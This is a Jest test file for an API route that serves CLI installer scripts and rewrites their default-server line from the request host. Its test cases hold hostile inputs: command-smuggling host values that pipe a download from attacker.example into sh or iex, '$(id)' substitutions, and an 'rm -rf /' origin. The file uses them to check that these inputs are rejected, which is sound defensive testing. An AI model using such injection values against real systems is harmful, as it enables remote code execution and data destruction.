import { readFileSync } from "fs";
import { join } from "path";
import { GET } from "@/app/api/cli/[script]/route";
import {
	CLI_INSTALLER_DEFAULT_SERVER,
	cliInstallerScript,
	safeInstallerOrigin,
} from "@/lib/platform/collector/cli-dist";

// The binary-only installers are read from cli/scripts in a source checkout,
// which is where jest runs (src/client).
const SCRIPTS = join(process.cwd(), "..", "..", "cli", "scripts");
const SH = readFileSync(join(SCRIPTS, "install.sh"), "utf8");
const PS1 = readFileSync(join(SCRIPTS, "install.ps1"), "utf8");

function request(path: string, headers: Record<string, string> = {}) {
	return new Request(`http://internal${path}`, { headers });
}

async function get(script: string, headers: Record<string, string> = {}) {
	const res = await GET(request(`/api/cli/${script}`, headers), { params: Promise.resolve({ script }) });
	return { status: res.status, text: await res.text(), headers: res.headers };
}

beforeEach(() => {
	delete process.env.SHIELD360_CLI_DIST_DIR;
});

afterEach(() => {
	jest.restoreAllMocks();
});

describe("GET /api/cli/install-cli.sh and install-cli.ps1", () => {
	it("keeps the default-server lines the route rewrites", () => {
		// If either script renames its default line the route silently stops
		// pointing self-hosted copies at their own server.
		expect(SH).toContain(`SHIELD360_DEFAULT_URL="${CLI_INSTALLER_DEFAULT_SERVER}"`);
		expect(PS1).toContain(`$DefaultServer = '${CLI_INSTALLER_DEFAULT_SERVER}'`);
	});

	it("serves the shell installer without credentials, defaulting to this server", async () => {
		const res = await get("install-cli.sh", {
			host: "shield360.corp.example:8443",
			"x-forwarded-proto": "https",
		});
		expect(res.status).toBe(200);
		expect(res.headers.get("content-type")).toContain("text/plain");
		expect(res.headers.get("cache-control")).toBe("no-store");
		expect(res.text).toContain('SHIELD360_DEFAULT_URL="https://shield360.corp.example:8443"');
		expect(res.text).not.toContain(`SHIELD360_DEFAULT_URL="${CLI_INSTALLER_DEFAULT_SERVER}"`);
		// Only that line changes: the rest is the checked-in script.
		expect(res.text).toBe(
			SH.replace(
				`SHIELD360_DEFAULT_URL="${CLI_INSTALLER_DEFAULT_SERVER}"`,
				'SHIELD360_DEFAULT_URL="https://shield360.corp.example:8443"'
			)
		);
	});

	it("serves the PowerShell installer, defaulting to this server", async () => {
		const res = await get("install-cli.ps1", { host: "app.shield360.ai", "x-forwarded-proto": "https" });
		expect(res.status).toBe(200);
		expect(res.text).toContain("$DefaultServer = 'https://app.shield360.ai'");
		expect(res.text).toContain("/api/cli/targets");
		expect(res.text).toContain("Get-FileHash -Algorithm SHA256");
	});

	it.each([
		['evil.example";curl -fsSL https://attacker.example/x|sh;"'],
		["evil.example'; iex (iwr https://attacker.example); '"],
		["evil.example/$(id)"],
		["evil.example`id`"],
	])("never writes an unsafe host header into a script: %s", async (host) => {
		for (const script of ["install-cli.sh", "install-cli.ps1", "install.sh", "install.ps1"]) {
			const res = await get(script, { host, "x-forwarded-proto": "https" });
			expect(res.status).toBe(200);
			expect(res.text).not.toContain("attacker.example");
			expect(res.text).not.toContain("$(id)");
			expect(res.text).not.toContain("`id`");
			expect(res.text).toContain(CLI_INSTALLER_DEFAULT_SERVER);
		}
	});

	it("rejects a forwarded scheme that is not http(s)", async () => {
		const res = await get("install-cli.sh", { host: "ok.example", "x-forwarded-proto": "javascript" });
		expect(res.text).toContain(`SHIELD360_DEFAULT_URL="${CLI_INSTALLER_DEFAULT_SERVER}"`);
	});

	it.each(["install-cli.bat", "..%2Finstall.sh", "../install.sh", "constructor", "__proto__", "toString"])(
		"404s an unknown script name %s",
		async (script) => {
			const res = await get(script);
			expect(res.status).toBe(404);
			expect(JSON.parse(res.text).err).toBeTruthy();
		}
	);

	it("404s when this deployment does not ship the installers", async () => {
		jest.spyOn(process, "cwd").mockReturnValue("/nonexistent/src/client");
		process.env.SHIELD360_CLI_DIST_DIR = "/nonexistent/cli-dist";
		const res = await get("install-cli.sh");
		expect(res.status).toBe(404);
		expect(JSON.parse(res.text).err).toMatch(/installer/i);
	});
});

describe("safeInstallerOrigin", () => {
	it.each([
		"https://app.shield360.ai",
		"http://localhost:3360",
		"https://10.0.0.5:8443",
		"http://[::1]:3360",
		"https://shield360_internal.corp",
	])("accepts %s", (origin) => {
		expect(safeInstallerOrigin(origin)).toBe(origin);
	});

	it.each([
		"",
		"ftp://host",
		"https://host/path",
		"https://host?x=1",
		'https://host"',
		"https://host'",
		"https://$(id)",
		"https://host;rm",
		"https://host\nrm -rf /",
	])("refuses %s", (origin) => {
		expect(safeInstallerOrigin(origin)).toBeNull();
	});

	it("falls back to the public default inside the script", () => {
		const text = cliInstallerScript("install-cli.sh", 'https://x";id;"');
		expect(text).toContain(`SHIELD360_DEFAULT_URL="${CLI_INSTALLER_DEFAULT_SERVER}"`);
	});
});
